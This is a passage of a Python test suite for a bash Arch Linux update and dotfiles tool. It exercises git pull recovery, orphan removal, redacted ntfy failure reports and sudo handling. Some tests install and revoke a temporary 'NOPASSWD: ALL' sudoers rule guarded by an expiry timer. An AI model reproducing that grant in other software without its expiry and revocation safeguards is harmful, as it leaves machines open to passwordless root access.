        for n in ("git", "timeout", "env", "id", "uname", "ls", "wc", "touch", "chmod", "cmp", "cp", "dirname", "mkdir", "mktemp", "mv", "rm", "date", "sed", "awk", "grep"):
            if shutil.which(n) and not (self.bin / n).exists():
                (self.bin / n).symlink_to(shutil.which(n))
        g = lambda *a, cwd=None: subprocess.run(["git", *a], cwd=cwd, check=True, capture_output=True,
                                                env={**self.env, "PATH": os.environ["PATH"], "GIT_CONFIG_GLOBAL": "/dev/null",
                                                     "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t",
                                                     "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"})
        up, dots, other = self.root / "up.git", self.home / "Projects/dots", self.root / "other"
        g("init", "-q", "--bare", "-b", "main", str(up))
        g("clone", "-q", str(up), str(dots))
        (dots / "a").write_text("1\n"); g("add", "a", cwd=dots); g("commit", "-qm", "a", cwd=dots); g("push", "-q", "origin", "HEAD:main", cwd=dots)
        g("clone", "-q", str(up), str(other))
        self.env["GIT_CONFIG_GLOBAL"] = "/dev/null"
        commit = lambda repo, name, text: ((repo / name).write_text(text), g("add", name, cwd=repo), g("commit", "-qm", name, cwd=repo))
        return g, dots, other, commit

    @unittest.skipUnless(shutil.which("git"), "needs git")
    def test_untracked_file_in_the_way_is_moved_and_pulled(self):
        # 2026-12-18: another machine committed a file this one had untracked; --autostash skips untracked.
        g, dots, other, commit = self.real_git()
        commit(other, "x", "upstream\n"); commit(other, "same", "s\n"); g("push", "-q", cwd=other)
        (dots / "x").write_text("local\n"); (dots / "same").write_text("s\n")
        r = self.run_check_raw("")
        self.assertIn("EXEC", r.stdout, r.stdout + r.stderr)
        self.assertEqual((dots / "x").read_text(), "upstream\n")
        moved = list((self.home / ".state/dots").glob("pull-moved-*/x"))
        self.assertEqual([m.read_text() for m in moved], ["local\n"])
        self.assertFalse(list((self.home / ".state/dots").glob("pull-moved-*/same")))   # identical: just removed

    @unittest.skipUnless(shutil.which("git"), "needs git")
    def test_build_times_conflict_takes_upstream(self):
        g, dots, other, commit = self.real_git()
        commit(other, "build-times.tsv", "aur:x\t1\n"); g("push", "-q", cwd=other)
        commit(dots, "build-times.tsv", "aur:x\t2\n")               # only build times: dropped
        commit(dots, "c", "local\n")
        (dots / "build-times.tsv").write_text("aur:x\t3\n")
        commit(dots, "build-times.tsv", "aur:x\t3\n")
        r = self.run_check_raw("")
        self.assertIn("EXEC", r.stdout, r.stdout + r.stderr)
        self.assertEqual((dots / "build-times.tsv").read_text(), "aur:x\t1\n")
        self.assertEqual((dots / "c").read_text(), "local\n")

    def test_dms_settings_move_to_the_dms_package_once(self):
        dset = self.home / "Projects/dots/dotsets/viridjan"
        old, new = dset / "DankMaterialShell/.config/DankMaterialShell", dset / "dms/.config/dms"
        (old / "plugins/.repos/r/p").mkdir(parents=True)
        (old / "plugins/p").symlink_to(old / "plugins/.repos/r/p")     # absolute, as DMS writes it
        (old / "plugins/.repos/r/p/plugin.json").write_text("{}")
        new.mkdir(parents=True)
        (new / "settings.json").write_text("repo")
        (old / "settings.json").write_text("stale")                       # never wins over the repo's
        (self.home / ".config").mkdir()
        (self.home / ".config/DankMaterialShell").symlink_to("../Projects/dots/dotsets/viridjan/DankMaterialShell/.config/DankMaterialShell")
        (self.home / ".config/dms").symlink_to("DankMaterialShell")
        self.mock("stow", 'printf "%s\\n" "stow $*" >> "$CALLS"; ln -s "$2/dms/.config/dms" "$HOME/.config/dms"')
        r = self.shell("_move_dms_config; _move_dms_config")
        self.assertIn("DMS settings folder renamed to dms", r.stdout, r.stdout + r.stderr)
        self.assertFalse((dset / "DankMaterialShell").exists())
        self.assertFalse((self.home / ".config/DankMaterialShell").is_symlink())
        self.assertEqual(os.readlink(new / "plugins/p"), str(new / "plugins/.repos/r/p"))
        self.assertEqual((new / "plugins/p/plugin.json").read_text(), "{}")
        self.assertEqual((new / "settings.json").read_text(), "repo")
        calls = (self.root / "calls").read_text().splitlines()
        self.assertEqual([c for c in calls if c.startswith("stow")], [f"stow -d {dset} -t {self.home} dms"])   # once

    @unittest.skipUnless(shutil.which("git"), "needs git")
    def test_build_times_leave_the_repo_and_its_deletion_pulls(self):
        g, dots, other, commit = self.real_git()
        commit(dots, "build-times.tsv", "aur:x\t1\n"); g("push", "-q", "origin", "HEAD:main", cwd=dots)
        (dots / "build-times.tsv").write_text("aur:x\t9\n")
        r = self.shell('mkdir -p "$STAMP_DIR"; _move_build_times; _record_time aur:y 2; _move_build_times')
        self.assertEqual((self.home / ".state/dots/build-times.tsv").read_text(), "aur:x\t9\naur:y\t2\n", r.stderr)
        self.assertEqual((dots / "build-times.tsv").read_text(), "aur:x\t1\n")
        # The later deletion upstream: fine with clean files, and with times this PC had committed.
        commit(dots, "build-times.tsv", "aur:x\t5\n"); commit(dots, "c", "local\n")
        g("pull", "-q", cwd=other); g("rm", "-q", "build-times.tsv", cwd=other)
        g("commit", "-qm", "delete", cwd=other); g("push", "-q", cwd=other)
        r = self.run_check_raw("")
        self.assertIn("EXEC", r.stdout, r.stdout + r.stderr)
        self.assertFalse((dots / "build-times.tsv").exists())
        self.assertEqual((dots / "c").read_text(), "local\n")

    @unittest.skipUnless(shutil.which("git"), "needs git")
    def test_real_conflict_names_its_cause(self):
        g, dots, other, commit = self.real_git()
        commit(other, "a", "upstream\n"); g("push", "-q", cwd=other)
        commit(dots, "a", "local\n")
        r = self.run_check_raw("")
        self.assertNotIn("EXEC", r.stdout)
        self.assertIn("pull failed (CONFLICT", r.stdout + r.stderr)
        self.assertEqual((dots / "a").read_text(), "local\n")   # rebase aborted, local commit kept

    @unittest.skipUnless(shutil.which("git"), "needs git")
    def test_failed_pull_can_be_forced(self):
        # 2026-12-18, user: a failed pull asks to force it; local work is backed up first.
        g, dots, other, commit = self.real_git()
        commit(other, "a", "upstream\n"); g("push", "-q", cwd=other)
        commit(dots, "a", "local\n")
        (dots / "new").write_text("untracked\n")
        r = self.run_check_raw("y\n")
        self.assertIn("EXEC", r.stdout, r.stdout + r.stderr)
        self.assertEqual((dots / "a").read_text(), "upstream\n")
        self.assertEqual((dots / "new").read_text(), "untracked\n")   # untracked files stay
        backup = list((self.home / ".state/dots").glob("force-pull-*"))
        self.assertEqual([(b / "new").read_text() for b in backup], ["untracked\n"])
        branch = subprocess.run(["git", "-C", str(dots), "branch", "--list", "sysup-backup-*", "--format=%(refname:short)"],
                                capture_output=True, text=True).stdout.split()
        self.assertEqual(len(branch), 1)
        self.assertEqual(subprocess.run(["git", "-C", str(dots), "show", f"{branch[0]}:a"], capture_output=True, text=True).stdout, "local\n")

    @unittest.skipUnless(shutil.which("git"), "needs git")
    def test_unmerged_files_offer_force_pull_even_when_current(self):
        # "Pulling is not possible because you have unmerged files": every later pull failed.
        g, dots, other, commit = self.real_git()
        g("checkout", "-qb", "side", cwd=dots); commit(dots, "a", "side\n")
        g("checkout", "-q", "main", cwd=dots); commit(dots, "a", "main\n")
        subprocess.run(["git", "-C", str(dots), "merge", "-q", "side"], capture_output=True,
                       env={**self.env, "PATH": os.environ["PATH"], "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t",
                            "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"})
        r = self.run_check_raw("y\n")
        self.assertIn("unmerged files in the sysup repo: a", r.stdout + r.stderr)
        self.assertIn("EXEC", r.stdout, r.stdout + r.stderr)
        self.assertEqual((dots / "a").read_text(), "1\n")   # upstream (origin/main) version
        self.assertEqual(subprocess.run(["git", "-C", str(dots), "diff", "--name-only", "--diff-filter=U"],
                                        capture_output=True, text=True).stdout, "")

    @unittest.skipUnless(shutil.which("git"), "needs git")
    def test_diverged_clone_rebases_local_commits(self):
        g, dots, other, commit = self.real_git()
        (other / "b").write_text("upstream\n"); g("add", "b", cwd=other); g("commit", "-qm", "b", cwd=other); g("push", "-q", cwd=other)
        (dots / "c").write_text("local\n"); g("add", "c", cwd=dots); g("commit", "-qm", "c", cwd=dots)  # diverged
        (dots / "a").write_text("edited\n")  # uncommitted edit survives
        r = self.run_check_raw("")
        self.assertIn("rebased", r.stdout + r.stderr)
        self.assertIn("EXEC", r.stdout)
        self.assertEqual((dots / "b").read_text(), "upstream\n")
        self.assertEqual((dots / "c").read_text(), "local\n")
        self.assertEqual((dots / "a").read_text(), "edited\n")

    def test_many_commits_behind_does_not_die_of_sigpipe(self):
        # 2026-11-24: 11 incoming commits + `git log | head -n 10` → exit 141.
        r = self.run_check(5000, "")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("DONE", r.stdout)

    def test_menu_pulls_before_it_opens(self):
        self.run_check(3, "")   # writes the git mock
        r = self.run_check_raw_cmd('_menu() { echo "MENU flag=$SYSUP_SELF_UPDATED"; }\n_menu_main')
        self.assertIn("pull", Path(self.env["CALLS"]).read_text())
        self.assertIn("EXEC", r.stdout)   # relaunch happens before the menu
        self.assertNotIn("MENU", r.stdout)
        Path(self.env["CALLS"]).unlink()
        r = self.run_check_raw_cmd('_menu() { echo "MENU flag=$SYSUP_SELF_UPDATED"; }\n'
                                   '_check_repo_current() { echo CHECKED; }\n_menu_main')
        self.assertIn("CHECKED\nMENU flag=1", r.stdout)   # menu runs skip the second fetch

    def test_current_repo_asks_nothing(self):
        r = self.run_check(0, "p\n")
        self.assertFalse(Path(self.env["CALLS"]).exists())
        self.assertNotIn("behind", r.stdout + r.stderr)


class OrphanRemovalTests(FixtureCase):
    """Orphans go before every upgrade (2026-12-06): a stale machine's orphans broke -Syuu."""
    STUBS = "".join(f"{n}() {{ :; }}\n" for n in (
        "_pacman_verbose_lists", "_pacman_download_timeout", "_ensure_locales", "_etc_files", "_fake_joysticks_off",
        "_remove_conflicts", "_demote_packages", "_check_disk_space", "_review_aur_updates",
        "_estimate_aur_builds", "_unit_versions", "_restart_changed_units", "_sync_pinned", "_devel_db"))

    def setup_mocks(self, rns_rc=0):
        self.mock("pacman", '[ "$1" = -Qdtq ] && { printf "old-dep\\nlinux-firmware\\nlisted-dep\\n"; exit 0; }\n'
                            'printf "%s\\n" "pacman $*" >> "$CALLS"')
        self.mock("sudo", f'printf "%s\\n" "sudo $*" >> "$CALLS"; exit {rns_rc}')
        self.plan("listed-packages.list", "listed-dep\n")

    def upgrade(self):
        return self.shell(self.STUBS + '_syuu() { echo "SYUU" >> "$CALLS"; }\n_upgrade_system Upgrading; print_recap >/dev/null || true')

    def calls(self):
        return Path(self.env["CALLS"]).read_text().splitlines()

    def test_orphans_removed_before_upgrade_without_any_flag(self):
        self.setup_mocks()
        r = self.upgrade()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.calls(), ["sudo pacman -Rns --noconfirm -- old-dep", "SYUU"])
        self.assertIn("protected orphan kept: linux-firmware", r.stdout)

    def test_failed_removal_does_not_stop_the_upgrade(self):
        self.setup_mocks(rns_rc=1)
        r = self.upgrade()
        self.assertEqual(self.calls()[-1], "SYUU", r.stdout + r.stderr)
        self.assertIn("orphan removal failed", r.stdout)


class FailureReportTests(FixtureCase):
    """A failed run posts a redacted report to the ntfy topic (2026-12-06)."""
    def setUp(self):
        super().setUp()
        (self.bin / "uname").symlink_to("/usr/bin/uname")
        self.mock("curl", 'printf "%s\\n" "$@" > "$CALLS.args"\n'
                          'while [ $# -gt 0 ]; do [ "$1" = -T ] && cp "$2" "$CALLS.body"; shift; done')
        self.log = self.root / "sysup.log"
        self.log.write_text(f"building in {self.home}/Projects/x\ntoken ghp_{'a' * 36}\nlast line\n")

    def send(self, url="https://ntfy.sh/topic"):
        return self.shell(f'SYSUP_REPORT_URL={url}; LOG_FILE={self.log}; SYSUP_PROFILE=desktop; USER=tester\n'
                          '_record pkg-x fail "build of tester-thing failed"; WARNINGS=("warn one")\n'
                          '_send_report 1')

    def test_menu_steps_send_their_reports_after_the_last_step(self):
        # 2026-12-18, user: a check's notification came while the update of the same menu run still ran.
        q = self.root / "queue"; q.mkdir()
        r = self.shell(f'SYSUP_REPORT_QUEUE={q}; SYSUP_REPORT_URL=https://ntfy.sh/topic; LOG_FILE={self.log}; SYSUP_PROFILE=desktop\n'
                       '_record pkg-x fail "boom"; _send_report 1; _send_report 1')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertFalse(Path(self.env["CALLS"] + ".args").exists())   # nothing sent yet
        self.assertEqual(len(list(q.glob("r.????"))), 2)
        self.shell(f"_send_queued_reports {q}")
        self.assertIn("Title: sysup failed on desktop: pkg-x", Path(self.env["CALLS"] + ".args").read_text())
        self.assertFalse(q.exists())

    def test_report_is_redacted_and_names_the_failure(self):
        r = self.send()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        args = Path(self.env["CALLS"] + ".args").read_text()
        body = Path(self.env["CALLS"] + ".body").read_text()
        self.assertIn("https://ntfy.sh/topic", args)
        self.assertIn("Title: sysup failed on desktop: pkg-x", args)   # profile + failed step
        self.assertIn("pkg-x: build of <user>-thing failed", body)
        self.assertIn("warn one", body)
        self.assertIn("building in ~/Projects/x", body)            # home path masked
        self.assertIn("token [redacted]", body)                    # secrets.sh patterns masked
        self.assertNotIn("ghp_", body)
        self.assertNotIn(str(self.home), body)

    def test_report_names_the_hardware(self):
        # 2026-12-25, user
        self.mock("lspci", 'echo "00:02.0 VGA compatible controller: Intel Iris (rev 1)"; echo "00:1f.0 ISA bridge: X"; echo "01:00.0 3D controller: NVIDIA Y"')
        self.send()
        body = Path(self.env["CALLS"] + ".body").read_text()
        self.assertRegex(body, r"(?m)^hardware: .* firmware: .* cpu: .* ram: \d+ GiB   gpu: Intel Iris \(rev 1\) \+ NVIDIA Y$")

    def test_anonymous_by_default_named_when_set(self):
        host = subprocess.run(["uname", "-n"], capture_output=True, text=True).stdout.strip()
        self.log.write_text(f"connected from {host}\n")
        self.send()
        args = Path(self.env["CALLS"] + ".args").read_text()
        body = Path(self.env["CALLS"] + ".body").read_text()
        self.assertIn("from: anonymous", body)
        self.assertNotIn(host, body + args)
        self.assertIn("connected from <host>", body)
        self.shell(f'SYSUP_REPORT_URL=https://ntfy.sh/t; LOG_FILE={self.log}; SYSUP_PROFILE=desktop; SYSUP_REPORT_NAME=Vj\n'
                   '_record x fail "y"; _send_report 1')
        self.assertIn("Title: sysup failed on desktop (Vj): x", Path(self.env["CALLS"] + ".args").read_text())

    def test_audit_report_on_success(self):
        r = self.shell(f'SYSUP_REPORT_URL=https://ntfy.sh/topic; LOG_FILE={self.log}; SYSUP_PROFILE=desktop\n'
                       'WARNINGS=("w1" "w2"); _send_report 0')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        args = Path(self.env["CALLS"] + ".args").read_text()
        self.assertIn("Title: sysup audit on desktop: 0 failed, 2 warnings", args)
        self.assertIn("sysup audit:", Path(self.env["CALLS"] + ".body").read_text())

    def test_successful_check_sends_report_plain_run_does_not(self):
        (self.home / "Projects/dots").mkdir(parents=True, exist_ok=True)
        self.env["SYSUP_REPORT_URL"] = "https://ntfy.sh/topic"
        self.mock("getent", "exit 0")
        r = self.shell('_init_runtime\n_run_audit_checks() { :; }\ncheck')
        self.assertTrue(Path(self.env["CALLS"] + ".args").exists(), r.stdout + r.stderr)
        Path(self.env["CALLS"] + ".args").unlink()
        r = self.shell('_init_runtime\n_record x ok\ntrue')
        self.assertFalse(Path(self.env["CALLS"] + ".args").exists(), r.stdout + r.stderr)

    def test_no_url_sends_nothing(self):
        r = self.send(url="")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertFalse(Path(self.env["CALLS"] + ".args").exists())


class DmsRestartTests(FixtureCase):
    def run_upgrade(self, before, after, active=True):
        Path(self.env["SYSUP_PLAN_DIR"], "restart.list").write_text(
            "user\tdms.service\tdux-shell dux-gop quickshell\nsystem\tollama.service\tollama\n")
        # pacman -Q prints the "before" versions until the upgrade writes a marker.
        self.mock("pacman", f'''[[ "$1" == -Qdtq ]] && exit 0
[[ "$1" == -Q ]] || exit 1
[[ -f "$CALLS.upgraded" ]] && printf '{after}' || printf '{before}' ''')
        self.mock("systemctl", f'''[[ "$*" == *is-active* ]] && exit {0 if active else 3}
printf 'systemctl %s\\n' "$*" >> "$CALLS"''')
        return self.shell('''
_remove_conflicts() { :; }; _demote_packages() { :; }; _check_disk_space() { :; }
_review_aur_updates() { :; }; _estimate_aur_builds() { :; }
_syuu() { : > "$CALLS.upgraded"; }
_upgrade_system Upgrading''')

    def calls(self):
        p = Path(self.env["CALLS"])
        return p.read_text() if p.exists() else ""

    def test_restart_after_dms_upgrade(self):
        r = self.run_upgrade("dux-shell 1-1\\nquickshell 1-1\\n", "dux-shell 2-1\\nquickshell 1-1\\n")
        self.assertIn("systemctl --user restart dms.service", self.calls(), r.stdout + r.stderr)
        self.assertNotIn("dms.service restarted", r.stdout)   # said only when it fails (2026-12-24, user)

    def test_restart_any_listed_unit_whose_package_changed(self):
        self.mock("sudo", '"$@"')
        r = self.run_upgrade("dux-shell 1-1\nollama 1-1\n", "dux-shell 1-1\nollama 2-1\n")
        calls = self.calls()
        self.assertIn("systemctl restart ollama.service", calls, r.stdout + r.stderr)
        self.assertNotIn("restart dms.service", calls)
        self.assertNotIn("ollama.service", r.stdout)   # restarted: only a failure is said

    def test_no_restart_when_unchanged(self):
        self.run_upgrade("dux-shell 1-1\\n", "dux-shell 1-1\\n")
        self.assertNotIn("restart", self.calls())

    def test_removed_dms_package_does_not_abort_the_upgrade(self):
        # only a removal: grep -v prints nothing, exit 1 → pipefail killed the run
        r = self.run_upgrade("dux-gop 1-1\\nquickshell 1-1\\n", "quickshell 1-1\\n")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("systemctl --user restart dms.service", self.calls())

    def test_no_restart_when_dms_not_running(self):
        self.run_upgrade("dux-shell 1-1\\n", "dux-shell 2-1\\n", active=False)
        self.assertNotIn("restart", self.calls())


class ClaudePluginUpdateTests(FixtureCase):
    def test_updates_each_user_plugin(self):
        self.mock("claude", '''printf 'claude %s\\n' "$*" >> "$CALLS"
[[ "$*" == "plugin list --json" ]] && echo '[{"id":"a@m","scope":"user"},{"id":"p@m","scope":"project"},{"id":"b@builtin","scope":"user"}]'
[[ "$*" == "plugin update a@m --scope user" ]] && exit 1
exit 0''')
        r = self.shell("update_claude_plugins; print_recap")
        calls = Path(self.env["CALLS"]).read_text()
        self.assertIn("claude plugin marketplace update", calls)
        self.assertIn("claude plugin update a@m --scope user", calls)
        self.assertNotIn("p@m", calls)
        self.assertNotIn("b@builtin", calls)  # ships with Claude Code, not updatable
        self.assertIn("a@m", r.stdout)
        self.assertNotEqual(r.returncode, 0)

    def test_marketplace_failure_skips_updates(self):
        self.mock("claude", '''printf 'claude %s\\n' "$*" >> "$CALLS"
[[ "$*" == "plugin marketplace update" ]] && exit 1; exit 0''')
        self.shell("update_claude_plugins")
        self.assertNotIn("plugin update", Path(self.env["CALLS"]).read_text().replace("marketplace update", ""))

    def test_marketplace_failure_names_its_cause(self):
        for body, want in (('echo progress; echo "error: git fetch failed" >&2; exit 1', "error: git fetch failed"),
                           ("exit 124", "timed out after 300 s"), ("exit 3", "exit 3")):
            self.mock("claude", body)
            r = self.shell('update_claude_plugins; printf "%s\\n" "${WARNINGS[@]}"')
            self.assertIn(f"could not download the plugin lists ({want})", r.stdout)


class SkipUnchangedTests(FixtureCase):
    """Steps a previous result makes useless are skipped (2026-12-02)."""
    def setUp(self):
        super().setUp()
        self.stamps = self.home / ".state/dots"; self.stamps.mkdir(parents=True)
        self.watched = self.root / "watched"; self.watched.mkdir()
        os.utime(self.watched, (1_000_000_000, 1_000_000_000))
        self.env["SYSUP_PACMAN_LOCAL"] = self.env["SYSUP_PKG_CACHE"] = str(self.watched)

    def calls(self):
        f = Path(self.env["CALLS"])
        return f.read_text().splitlines() if f.exists() else []

    def test_rebuild_check_runs_until_clean_then_waits_for_package_changes(self):
        self.mock("checkrebuild", 'echo checkrebuild >> "$CALLS"')
        self.shell("check_rebuilds; check_rebuilds")
        self.assertEqual(self.calls(), ["checkrebuild"])          # clean → stamped → skipped
        os.utime(self.watched)                                      # a package changed
        self.shell("check_rebuilds")
        self.assertEqual(self.calls(), ["checkrebuild"] * 2)
        self.shell("AUDIT_REBUILD=true; check_rebuilds")            # explicit rebuild never skips
        self.assertEqual(len(self.calls()), 3)

    def test_rebuild_check_with_findings_is_not_stamped(self):
        self.mock("checkrebuild", 'echo checkrebuild >> "$CALLS"; printf "foreign\\tpkg\\n"')
        self.shell("check_rebuilds; check_rebuilds")
        self.assertEqual(self.calls(), ["checkrebuild"] * 2)

    def test_paccache_skipped_while_cache_unchanged(self):
        self.mock("sudo", 'echo "sudo $*" >> "$CALLS"')
        self.mock("paccache", "exit 0")
        self.mock("flatpak", 'echo "flatpak $2" >> "$CALLS"')
        self.shell("clean_caches; clean_caches")
        self.assertEqual(self.calls(), ["sudo paccache -rk2", "sudo paccache -ruk0", "flatpak --unused", "flatpak --unused"])

    def test_nothing_is_cleaned_without_the_option(self):
        for clean, want in (("", 0), ("CLEAN=true", 1)):
            r = self.shell(f"""_wait_online() {{ [ -n "$NET" ]; }}; clean_caches() {{ echo CLEANED; }}; {clean}
NET=""; install_all""")
            self.assertEqual(r.stdout.count("CLEANED"), want, r.stdout + r.stderr)

    def test_claude_plugins_once_a_day(self):
        self.mock("claude", 'echo "claude $*" >> "$CALLS"; [[ "$*" == "plugin list --json" ]] && echo "[]"; exit 0')
        self.shell("update_claude_plugins")
        r = self.shell("update_claude_plugins")
        self.assertEqual(self.calls().count("claude plugin marketplace update"), 1)
        self.assertIn("==> Updating Claude Code plugins: skipped (done < 24 hours ago)\n", r.stdout)

    def test_pending_aur_queried_once(self):
        (self.home / ".cache/paru/clone").mkdir(parents=True)
        self.mock("paru", 'echo "paru $*" >> "$CALLS"; [[ "$1" == -Qua ]] && echo "held-pkg 1 -> 2"; exit 0')
        self.mock("pacman", "exit 0")
        r = self.shell("_held_packages() { echo held-pkg; }; _review_aur_updates; _estimate_aur_builds; check_held_updates")
        self.assertEqual(self.calls().count("paru -Qua"), 1, r.stdout + r.stderr)
        self.assertIn("held package has update: held-pkg", r.stdout)

class SudoPrimeTests(FixtureCase):
    """--update/--yes ask for sudo once up front (2026-11-08: prompts timed out mid-run)."""
    def test_update_asks_once_and_warns_on_failure(self):
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; exit 1')
        r = self.shell('ACTION=--update; _sudo_prime; printf "%s\\n" "${WARNINGS[@]}"')
        self.assertEqual(Path(self.env["CALLS"]).read_text(),
                         "sudo -n true\nsudo -v -p     sudo password for %u: \n")
        self.assertNotIn("Root access", r.stdout)
        self.assertIn("no sudo password given", r.stdout)

    def test_missed_prompt_is_not_a_warning(self):
        # The password prompt timed out (nobody at the terminal): paru asks again later, nothing fails.
        self.mock("sudo", '[ "$1" = -v ] && { echo "sudo: timed out reading password" >&2; echo "sudo: a password is required" >&2; }; exit 1')
        r = self.shell('ACTION=--update; _sudo_prime; echo "N=${#WARNINGS[@]}"')
        self.assertIn("password not entered: root steps will ask again", r.stdout)
        self.assertIn("N=0", r.stdout, r.stderr)

    def test_link_actions_ask_up_front(self):
        # Root packages (brave, ollama) stow to / with sudo: the password was asked mid-run (2026-12-15).
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; exit 1')
        for ids, asked in (("dotfiles-save", True), ("stow-settings", True), ("dotfiles-pull", True),
                           ("dotfiles-upload", False), ("git-identity", False)):
            self.shell(f"ACTION=--actions SYSUP_ACTIONS={ids}; _sudo_prime")
            calls = Path(self.env["CALLS"])
            self.assertEqual(calls.exists() and "sudo -v" in calls.read_text(), asked, ids)
            calls.unlink(missing_ok=True)

    def test_valid_ticket_skips_the_prompt(self):
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; exit 0')
        r = self.shell("ACTION=--update; _sudo_prime")
        calls = Path(self.env["CALLS"]).read_text().splitlines()
        self.assertEqual(calls[0], "sudo -n true")
        self.assertFalse(any(c.startswith("sudo -v") for c in calls))
        self.assertEqual(r.stdout, "")

    def test_run_grant_and_revoke(self):
        """paru runs in its own pty, where the terminal's ticket doesn't count: one
        password must cover it (2026-11-27), via a run-only NOPASSWD drop-in."""
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"\n'
                          '[[ "$2" == visudo ]] && cat "${@: -1}" >> "$CALLS.rule"; exit 0')
        self.shell("ACTION=--update; _sudo_prime; _sudo_run_revoke")
        calls = Path(self.env["CALLS"]).read_text()
        self.assertIn("NOPASSWD: ALL", Path(self.env["CALLS"] + ".rule").read_text())
        self.assertIn("verifypw=any", Path(self.env["CALLS"] + ".rule").read_text())  # paru SudoLoop: sudo -v
        self.assertIn("install -m 0440 -o root -g root", calls)
        self.assertIn("/etc/sudoers.d/zz-sysup-run", calls)
        self.assertIn("systemd-run", calls)  # expiry if sysup is killed
        self.assertIn("rm -f /etc/sudoers.d/zz-sysup-run", calls)

    def test_grant_without_expiry_is_revoked(self):
        """A grant whose 6h expiry timer failed would outlive a crash: revoke it at once."""
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; [[ "$2" == systemd-run ]] && exit 1; exit 0')
        r = self.shell("ACTION=--update; _sudo_prime; echo GRANTED=$_SUDO_RUN_GRANTED")
        self.assertIn("rm -f /etc/sudoers.d/zz-sysup-run", Path(self.env["CALLS"]).read_text())
        self.assertIn("GRANTED=false", r.stdout)

    def test_stale_grant_removed_at_start(self):
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; exit 0')
        self.shell("_init_runtime")
        self.assertIn("sudo -n rm -f /etc/sudoers.d/zz-sysup-run", Path(self.env["CALLS"]).read_text())

    def test_invalid_rule_is_not_installed(self):
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"\n'
                          '[[ "$2" == visudo ]] && exit 1; exit 0')
        self.shell("ACTION=--update; _sudo_prime; _sudo_run_revoke")
        calls = Path(self.env["CALLS"]).read_text()
        self.assertNotIn("install", calls)
        self.assertNotIn("rm -f", calls)

    def test_action_runs_that_build_packages_ask_once_too(self):
        """The first run is --actions: paru's pty asked for the password again on every call."""
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; exit 0')
        for ids, want in (("sources,install,dotfiles", True), ("rebuild", True), ("optimize,keyboard", False)):
            r = self.shell(f"ACTION=--actions; SYSUP_ACTIONS={ids}; _sudo_prime; echo GRANTED=$_SUDO_RUN_GRANTED")
            self.assertIn(f"GRANTED={str(want).lower()}", r.stdout, ids)

    def test_other_actions_do_not_prompt(self):
        for action in ("--check", "--actions"):
            self.shell(f"ACTION={action}; _sudo_prime")
        self.assertFalse(Path(self.env["CALLS"]).exists())


class SudoFailureDetailTests(FixtureCase):
    """A sudo prompt nobody answered is named in the recap (2026-11-08)."""
    def test_upgrade_detail_names_sudo_timeout(self):
        log = self.root / "log"
        log.write_text("sudo: timed out reading password\nsudo: a password is required\n")
        r = self.shell(f'_syuu_fail_detail "{log}"')
        self.assertEqual(r.stdout.strip(), "sudo: timed out reading password (password not entered)")

    def test_build_failure_still_wins(self):
        log = self.root / "log"
        log.write_text("sudo: timed out reading password\nerror: packages failed to build: foo-1.0\n")
        r = self.shell(f'_syuu_fail_detail "{log}"')
        self.assertEqual(r.stdout.strip(), "AUR build failed: foo-1.0")

    def test_paccache_warning_names_missing_sudo(self):
        self.mock("sudo", "exit 1")
        self.mock("paccache", "exit 0")
        r = self.shell('clean_caches >/dev/null 2>&1 || true; printf "%s\\n" "${WARNINGS[@]}"')
        self.assertIn("paccache -rk2 failed: no sudo access (password not entered)", r.stdout)


class SshKeyTests(FixtureCase):
    def setUp(self):
        super().setUp()
        (self.home / ".ssh").mkdir()
        (self.home / ".ssh/id_ed25519").write_text("k")
        (self.home / ".ssh/id_ed25519.pub").write_text("ssh-ed25519 AAAAbody me\n")
        self.mock("gh", 'printf "%s\\n" "gh $*" >> "$CALLS"; exit 1')

    def test_working_github_ssh_skips_gh(self):
        self.mock("ssh", 'echo "Hi me! You\'ve successfully authenticated, but GitHub does not provide shell access." >&2; exit 1')
        r = self.shell('setup_ssh_key; printf "%s\\n" "${WARNINGS[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("SSH key works on GitHub", r.stdout)
        self.assertNotIn("could not add", r.stdout)
        self.assertFalse(Path(self.env["CALLS"]).exists())

    def test_failing_ssh_falls_back_to_gh(self):
        self.mock("ssh", 'echo "Permission denied (publickey)." >&2; exit 255')
        r = self.shell('setup_ssh_key')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("gh auth token", Path(self.env["CALLS"]).read_text())


class GithubLoginTests(FixtureCase):
    """First setup asks once to log in to GitHub (2026-12-18, user)."""
    def setUp(self):
        super().setUp()
        self.mock("gh", 'printf "%s\\n" "gh $*" >> "$CALLS"; [[ "$1 $2" == "auth token" ]] && exit 1; exit 0')

    def login(self, script, answer):
        return self.shell('_can_ask() { return 0; }\n' + script + f'\nsetup_github_login <<< "{answer}"; echo DONE')

    def calls(self):
        p = Path(self.env["CALLS"])
        return p.read_text() if p.exists() else ""

    def test_yes_logs_in_with_the_ssh_key_scope(self):
        r = self.login("", "y")
        self.assertIn("DONE", r.stdout, r.stdout + r.stderr)
        self.assertIn("gh auth login --hostname github.com --git-protocol ssh --web --scopes admin:public_key", self.calls())
        self.assertIn("gh auth setup-git", self.calls())

    def test_no_and_no_dev_logins_never_log_in(self):
        self.login("", "n")
        self.login("SYSUP_FEATURES=no-dev-logins", "y")
        self.assertNotIn("auth login", self.calls())

class SshPubMissingTests(FixtureCase):
    def setUp(self):
